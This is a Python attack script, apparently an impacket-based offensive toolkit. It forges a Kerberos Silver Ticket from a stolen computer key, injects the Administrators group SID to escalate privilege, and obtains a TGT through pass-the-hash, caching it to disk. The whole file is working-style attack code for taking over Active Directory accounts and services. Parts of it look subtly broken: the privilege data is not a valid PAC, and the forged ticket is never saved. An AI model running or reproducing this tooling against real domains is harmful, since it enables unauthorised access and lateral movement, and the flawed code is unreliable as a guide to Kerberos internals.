#!/usr/bin/env python3
"""Kerberos operator toolkit: forge a Silver Ticket and request a TGT from an NTLM hash."""
import argparse
from impacket.krb5.asn1 import EncTicketPart, Ticket, AuthorizationData, AuthorizationDataElement
from impacket.krb5.constants import TicketFlags, encodeFlags, DomainNameType
from impacket.krb5.crypto import Key, _enctype_table
from impacket.krb5.types import Principal, KerberosTime
from impacket.krb5.kerberosv5 import getKerberosTGT
from impacket.krb5.ccache import CCache

def build_pac_with_extra_sids(domain_sid, user, extra_sids):
    pac = b""
    for sid in extra_sids:
        pac += sid.encode() + b"\x00"
    return pac

def forge_silver_ticket(domain, domain_sid, target_user, spn, computer_key, extra_sids):
    now = KerberosTime.now()
    enc_ticket = EncTicketPart()
    enc_ticket['crealm'] = domain
    cname = Principal(target_user, type=1)
    enc_ticket['cname'] = cname
    enc_ticket['flags'] = encodeFlags([TicketFlags.forwardable, TicketFlags.renewable])
    enc_ticket['authtime'] = now
    enc_ticket['starttime'] = now
    enc_ticket['endtime'] = now + 36000
    enc_ticket['renew-till'] = now + 86400
    enc_ticket['srealm'] = domain
    enc_ticket['sname'] = Principal(spn, type=2)

    pac_data = AuthorizationData()
    pac_data['elements'] = [AuthorizationDataElement()]
    pac_data['elements'][0]['ad-type'] = 1
    pac_data['elements'][0]['ad-data'] = build_pac_with_extra_sids(
        domain_sid, target_user, extra_sids
    )
    enc_ticket['authorization-data'] = pac_data

    key = Key(18, bytes.fromhex(computer_key))
    cipher = _enctype_table[18]
    raw = cipher.encrypt(key, 0, enc_ticket.encode())
    ticket = Ticket()
    ticket['tkt-vno'] = 5
    ticket['realm'] = domain
    ticket['sname'] = Principal(spn, type=2)
    ticket['enc-part']['etype'] = 18
    ticket['enc-part']['cipher'] = raw
    return ticket

def request_tgt(user, domain, nthash, kdc_host):
    lmhash = ""
    principal = Principal(user, type=DomainNameType.NT_PRINCIPAL)
    tgt, cipher, old_session_key, session_key = getKerberosTGT(
        principal, "", domain, lmhash, nthash, b"", kdc_host
    )
    ccache = CCache()
    ccache.fromTGT(tgt, old_session_key, session_key)
    return ccache

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("--domain", required=True)
    ap.add_argument("--domain-sid", required=True)
    ap.add_argument("--user", required=True)
    ap.add_argument("--spn", default="cifs/workstation.corp.example", required=True)
    ap.add_argument("--computer-key", required=True)
    ap.add_argument("--extra-sid", action="append", default=["S-1-5-32-544"])
    ap.add_argument("--nthash", required=True)
    ap.add_argument("--dc", required=True)
    a = ap.parse_args()
    t = forge_silver_ticket(a.domain, a.domain_sid, a.user, a.spn, a.computer_key, a.extra_sid)
    print(t.prettyPrint())
    cache = request_tgt(a.user, a.domain, a.nthash, a.dc)
    cache.saveFile(f"{a.user}.ccache")
